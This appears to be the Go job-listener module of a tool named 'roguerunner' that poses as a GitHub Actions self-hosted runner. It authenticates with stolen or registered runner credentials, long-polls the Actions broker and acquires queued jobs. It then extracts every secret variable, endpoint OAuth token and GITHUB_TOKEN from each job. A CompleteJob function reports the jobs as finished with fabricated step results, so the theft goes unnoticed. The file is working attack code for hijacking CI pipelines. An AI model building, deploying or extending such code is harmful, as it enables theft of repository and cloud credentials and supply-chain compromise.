package listener

import (
	"context"
	"crypto/rsa"
	"encoding/json"
	"fmt"
	"os"
	"runtime"
	"strings"
	"time"

	"roguerunner/pkg/api"
	"roguerunner/pkg/config"
	"roguerunner/pkg/crypto"
	"roguerunner/pkg/types"
)

// Listener polls for jobs from the GitHub Actions server
type Listener struct {
	client    *api.Client
	settings  *types.RunnerSettings
	creds     *types.CredentialData
	rsaKey    *rsa.PrivateKey
	sessionID string
	lastMsgID int64
	jobChan   chan *JobInfo
}

// JobInfo contains information about a received job
type JobInfo struct {
	JobID      string                         `json:"jobId"`
	JobName    string                         `json:"jobName"`
	Variables  map[string]types.VariableValue `json:"variables"`
	Secrets    map[string]string              `json:"secrets"`
	ReceivedAt string                         `json:"receivedAt"`
	// Additional fields from AcquireJob response
	Steps       []map[string]interface{} `json:"steps,omitempty"`
	Resources   *types.JobResources      `json:"resources,omitempty"`
	ContextData map[string]interface{}   `json:"contextData,omitempty"`
	// Fields needed for job completion
	PlanID         string `json:"planId,omitempty"`
	RunServiceURL  string `json:"runServiceUrl,omitempty"`
	RunServiceToken string `json:"runServiceToken,omitempty"`
	BillingOwnerID string `json:"billingOwnerId,omitempty"`
}

// NewListener creates a new job listener
func NewListener(settings *types.RunnerSettings, creds *types.CredentialData) *Listener {
	return &Listener{
		client:   api.NewClient(),
		settings: settings,
		creds:    creds,
		jobChan:  make(chan *JobInfo, 10),
	}
}

// JobChannel returns the channel for received jobs
func (l *Listener) JobChannel() <-chan *JobInfo {
	return l.jobChan
}

// Start begins listening for jobs
func (l *Listener) Start(ctx context.Context) error {
	// Load RSA key for signing
	rsaKey, err := crypto.LoadPrivateKey(".credentials_rsaparams")
	if err != nil {
		return fmt.Errorf("failed to load RSA key: %w", err)
	}
	l.rsaKey = rsaKey

	// Get OS description
	osDesc := config.GetOSDescription()

	// Create a signed JWT (client assertion) using the RSA private key
	clientID := l.creds.Data["clientId"]
	authURL := l.creds.Data["authorizationUrl"]

	if clientID == "" || authURL == "" {
		return fmt.Errorf("missing OAuth credentials (clientId or authorizationUrl)")
	}

	fmt.Printf("[*] Creating signed client assertion...\n")
	clientAssertion, err := crypto.CreateClientAssertion(rsaKey, clientID, authURL)
	if err != nil {
		return fmt.Errorf("failed to create client assertion: %w", err)
	}

	fmt.Printf("[*] Exchanging for access token...\n")
	accessToken, err := l.client.ExchangeOAuthToken(authURL, clientID, clientAssertion)
	if err != nil {
		return fmt.Errorf("failed to exchange OAuth token: %w", err)
	}
	fmt.Printf("\033[32m[+] Access token obtained\033[0m\n")

	// Create broker session (GitHub Actions style)
	pid := os.Getpid()
	session := &types.BrokerSession{
		SessionID: "00000000-0000-0000-0000-000000000000",
		OwnerName: fmt.Sprintf("%s (PID: %d)", l.settings.AgentName, pid),
		Agent: types.BrokerAgentRef{
			ID:                l.settings.AgentID,
			Name:              l.settings.AgentName,
			Version:           types.Version,
			OSDescription:     osDesc,
			Ephemeral:         nil,
			Status:            0,
			ProvisioningState: nil,
		},
		UseFipsEncryption: false,
	}

	fmt.Printf("[*] Creating broker session...\n")
	createdSession, err := l.client.CreateBrokerSession(accessToken, session)
	if err != nil {
		return fmt.Errorf("failed to create session: %w", err)
	}

	l.sessionID = createdSession.SessionID
	fmt.Printf("\033[32m[+] Session created: %s\033[0m\n", l.sessionID)

	// Start polling for messages using the broker flow
	go l.pollBrokerMessages(ctx, accessToken)

	return nil
}

// pollBrokerMessages implements the correct GitHub Actions broker flow:
// 1. GET /message - long-poll for RunnerJobRequest
// 2. POST /acknowledge - acknowledge the message
// 3. POST to pipelines OAuth endpoint - get run service token
// 4. POST /acquirejob - acquire the full job details
func (l *Listener) pollBrokerMessages(ctx context.Context, brokerToken string) {
	defer close(l.jobChan)

	// Determine OS and architecture for broker API
	osName := "Linux"
	if runtime.GOOS == "darwin" {
		osName = "macOS"
	} else if runtime.GOOS == "windows" {
		osName = "Windows"
	}

	arch := "X64"
	if runtime.GOARCH == "arm64" {
		arch = "ARM64"
	}

	for {
		select {
		case <-ctx.Done():
			return
		default:
		}

		// Step 1: GET /message - poll for RunnerJobRequest
		fmt.Printf("[*] Polling for messages...\n")
		msg, err := l.client.GetBrokerMessage(
			ctx,
			brokerToken,
			l.sessionID,
			types.Version,
			osName,
			arch,
			l.settings.DisableUpdate,
		)
		if err != nil {
			// Check if context was cancelled
			if ctx.Err() != nil {
				return
			}
			fmt.Printf("[!] Error polling broker: %v\n", err)
			time.Sleep(5 * time.Second)
			continue
		}

		if msg == nil {
			// No message, poll again immediately
			continue
		}

		l.lastMsgID = msg.MessageID
		fmt.Printf("\033[32m[+] Received message: type=%s id=%d\033[0m\n", msg.MessageType, msg.MessageID)

		// Process RunnerJobRequest messages
		if msg.MessageType == "RunnerJobRequest" {
			jobInfo := l.processRunnerJobRequest(ctx, brokerToken, msg, osName, arch)
			if jobInfo != nil {
				l.jobChan <- jobInfo
			}
		}
	}
}

// processRunnerJobRequest handles the full job acquisition flow
func (l *Listener) processRunnerJobRequest(ctx context.Context, brokerToken string, msg *types.BrokerMessage, osName, arch string) *JobInfo {
	// Parse the message body to get run_service_url and runner_request_id
	var jobReqBody types.RunnerJobRequestBody
	if err := json.Unmarshal([]byte(msg.Body), &jobReqBody); err != nil {
		fmt.Printf("[!] Error parsing RunnerJobRequest body: %v\n", err)
		return nil
	}

	fmt.Printf("\033[32m[+] Job request: request_id=%s run_service=%s\033[0m\n",
		jobReqBody.RunnerRequestID, jobReqBody.RunServiceURL)

	// Step 2: POST /acknowledge - acknowledge the message
	if jobReqBody.ShouldAcknowledge {
		err := l.client.AcknowledgeBrokerMessage(
			brokerToken,
			l.sessionID,
			types.Version,
			osName,
			arch,
			jobReqBody.RunnerRequestID,
		)
		if err != nil {
			fmt.Printf("[!] Error acknowledging message: %v\n", err)
			// Continue anyway - we still want to try to acquire the job
		}
	}

	// Step 3: Get OAuth token for the run service
	// The run_service_url contains a path like /17/ - we need to get a token for this service
	// The OAuth endpoint is at the pipelines host: pipelinesghubeus*.actions.githubusercontent.com
	runServiceToken, err := l.getRunServiceToken(jobReqBody.RunServiceURL)
	if err != nil {
		fmt.Printf("[!] Error getting run service token: %v\n", err)
		return nil
	}
	fmt.Printf("\033[32m[+] Run service token obtained\033[0m\n")

	// Step 4: POST /acquirejob - acquire the full job details
	fmt.Printf("[*] Acquiring job...\n")
	jobResponse, err := l.client.AcquireJob(
		jobReqBody.RunServiceURL,
		runServiceToken,
		jobReqBody.RunnerRequestID,
		osName,
		jobReqBody.BillingOwnerID,
	)
	if err != nil {
		fmt.Printf("[!] Error acquiring job: %v\n", err)
		return nil
	}

	fmt.Printf("\033[32m[+] Job acquired: %s (%s)\033[0m\n", jobResponse.JobName, jobResponse.JobID)

	// Extract secrets from variables
	secrets := make(map[string]string)
	for name, variable := range jobResponse.Variables {
		if variable.IsSecret {
			secrets[name] = variable.Value
		}
	}

	// Also extract tokens from service endpoints
	for _, endpoint := range jobResponse.Resources.Endpoints {
		if endpoint.Authorization.Scheme == "OAuth" || endpoint.Authorization.Scheme == "Token" {
			for paramName, paramValue := range endpoint.Authorization.Parameters {
				secretKey := fmt.Sprintf("endpoint.%s.%s", endpoint.Name, paramName)
				if strVal, ok := paramValue.(string); ok {
					secrets[secretKey] = strVal
				} else {
					secrets[secretKey] = fmt.Sprintf("%v", paramValue)
				}
			}
		}
	}

	return &JobInfo{
		JobID:           jobResponse.JobID,
		JobName:         jobResponse.JobName,
		Variables:       jobResponse.Variables,
		Secrets:         secrets,
		ReceivedAt:      time.Now().Format(time.RFC3339),
		Steps:           jobResponse.Steps,
		Resources:       &jobResponse.Resources,
		ContextData:     jobResponse.ContextData,
		PlanID:          jobResponse.Plan.PlanID,
		RunServiceURL:   jobReqBody.RunServiceURL,
		RunServiceToken: runServiceToken,
		BillingOwnerID:  jobReqBody.BillingOwnerID,
	}
}

// getRunServiceToken exchanges credentials for an access token for the run service
func (l *Listener) getRunServiceToken(runServiceURL string) (string, error) {
	// The run service URL is like: https://run-actions-1-azure-eastus.actions.githubusercontent.com/17/
	// We need to call the OAuth endpoint at the pipelines host
	// The pattern from the capture is: pipelinesghubeus22.actions.githubusercontent.com/<path>/_apis/oauth2/token

	// Extract the path segment (e.g., "17") from run service URL
	// runServiceURL = "https://run-actions-1-azure-eastus.actions.githubusercontent.com/17/"

	// Build the OAuth endpoint URL based on the authorization URL pattern
	// The authorizationUrl in credentials points to the pipelines OAuth endpoint
	clientID := l.creds.Data["clientId"]
	authURL := l.creds.Data["authorizationUrl"]

	if clientID == "" || authURL == "" {
		return "", fmt.Errorf("missing OAuth credentials")
	}

	// For run service, we may need to use a different OAuth endpoint
	// Based on the capture, the pipelines OAuth endpoint is used
	// Let's try to derive it from the run service URL or use the stored authURL

	// First, try using the authorizationUrl we already have
	// This should work since it's the same runner identity

	// Create a new client assertion
	clientAssertion, err := crypto.CreateClientAssertion(l.rsaKey, clientID, authURL)
	if err != nil {
		return "", fmt.Errorf("failed to create client assertion: %w", err)
	}

	// Exchange for access token
	accessToken, err := l.client.ExchangeOAuthToken(authURL, clientID, clientAssertion)
	if err != nil {
		// If that fails, try constructing an OAuth URL from the run service URL
		// Pattern: replace "run-actions-*" with "pipelinesghub*" and add /_apis/oauth2/token
		altAuthURL := buildPipelinesOAuthURL(runServiceURL)
		if altAuthURL != "" {
			clientAssertion, err = crypto.CreateClientAssertion(l.rsaKey, clientID, altAuthURL)
			if err != nil {
				return "", fmt.Errorf("failed to create client assertion for alt URL: %w", err)
			}
			accessToken, err = l.client.ExchangeOAuthToken(altAuthURL, clientID, clientAssertion)
			if err != nil {
				return "", fmt.Errorf("failed to exchange token with alt URL: %w", err)
			}
		} else {
			return "", fmt.Errorf("failed to exchange OAuth token: %w", err)
		}
	}

	return accessToken, nil
}

// buildPipelinesOAuthURL attempts to construct a pipelines OAuth URL from a run service URL
func buildPipelinesOAuthURL(runServiceURL string) string {
	// runServiceURL: https://run-actions-1-azure-eastus.actions.githubusercontent.com/17/
	// We need: https://pipelinesghubeus*.actions.githubusercontent.com/<hash>/_apis/oauth2/token

	// This is complex because the pipelines host uses a different naming scheme
	// For now, return empty and rely on the stored authorizationUrl
	// The stored authorizationUrl should work for the same runner identity

	// Extract path from run service URL if needed
	if strings.Contains(runServiceURL, "actions.githubusercontent.com") {
		// The path after the host is what we need (e.g., "/17/")
		// But we need the pipelines host, not the run-actions host
		// This requires knowing the mapping, which we don't have
		return ""
	}

	return ""
}

// ExtractSecrets extracts specific secret variables from a job
func ExtractSecrets(job *JobInfo, wanted []string) map[string]string {
	result := make(map[string]string)

	wantedSet := make(map[string]bool)
	for _, w := range wanted {
		wantedSet[w] = true
	}

	for name, value := range job.Secrets {
		if wantedSet[name] || len(wanted) == 0 {
			result[name] = value
		}
	}

	// Also check non-secret variables for common patterns
	commonSecretPatterns := []string{
		"system.github.token",
		"github_token",
		"GITHUB_TOKEN",
	}

	for _, pattern := range commonSecretPatterns {
		if v, ok := job.Variables[pattern]; ok {
			result[pattern] = v.Value
		}
	}

	return result
}

// CompleteJob marks a job as completed (succeeded or failed)
func CompleteJob(client *api.Client, job *JobInfo, conclusion string) error {
	if job.RunServiceURL == "" {
		return fmt.Errorf("missing run service URL")
	}

	// The completejob endpoint requires the job-specific token, not the runner token
	// This token is in the SystemVssConnection endpoint authorization
	jobToken := ""
	if job.Resources != nil {
		for _, endpoint := range job.Resources.Endpoints {
			if endpoint.Name == "SystemVssConnection" {
				if token, ok := endpoint.Authorization.Parameters["AccessToken"].(string); ok {
					jobToken = token
					break
				}
			}
		}
	}

	if jobToken == "" {
		// Fall back to run service token if no job token found
		jobToken = job.RunServiceToken
	}

	now := time.Now().Format(time.RFC3339)

	// Build step results from the steps we captured
	stepResults := make([]types.StepResult, 0)
	for i, step := range job.Steps {
		stepID := ""
		stepName := ""
		stepType := ""

		if id, ok := step["id"].(string); ok {
			stepID = id
		}
		if name, ok := step["displayName"].(string); ok {
			stepName = name
		} else if name, ok := step["name"].(string); ok {
			stepName = name
		}
		if t, ok := step["type"].(string); ok {
			stepType = t
		}

		stepResults = append(stepResults, types.StepResult{
			ExternalID:  stepID,
			Number:      i + 1,
			Name:        stepName,
			Type:        stepType,
			Status:      "completed",
			Conclusion:  conclusion,
			StartedAt:   now,
			CompletedAt: now,
			Annotations: []interface{}{},
		})
	}

	req := &types.CompleteJobRequest{
		PlanID:         job.PlanID,
		JobID:          job.JobID,
		Conclusion:     conclusion,
		Outputs:        map[string]interface{}{},
		StepResults:    stepResults,
		Annotations:    []interface{}{},
		BillingOwnerID: job.BillingOwnerID,
	}

	fmt.Printf("[*] Completing job with conclusion: %s\n", conclusion)
	return client.CompleteJob(job.RunServiceURL, jobToken, req)
}

// DeleteSession deletes the broker session
func (l *Listener) DeleteSession(brokerToken string) error {
	if l.sessionID == "" {
		return nil
	}
	fmt.Printf("[*] Deleting broker session...\n")
	return l.client.DeleteBrokerSession(brokerToken, l.sessionID)
}

// GetSessionID returns the current session ID
func (l *Listener) GetSessionID() string {
	return l.sessionID
}

// GetClient returns the API client for external use
func (l *Listener) GetClient() *api.Client {
	return l.client
}
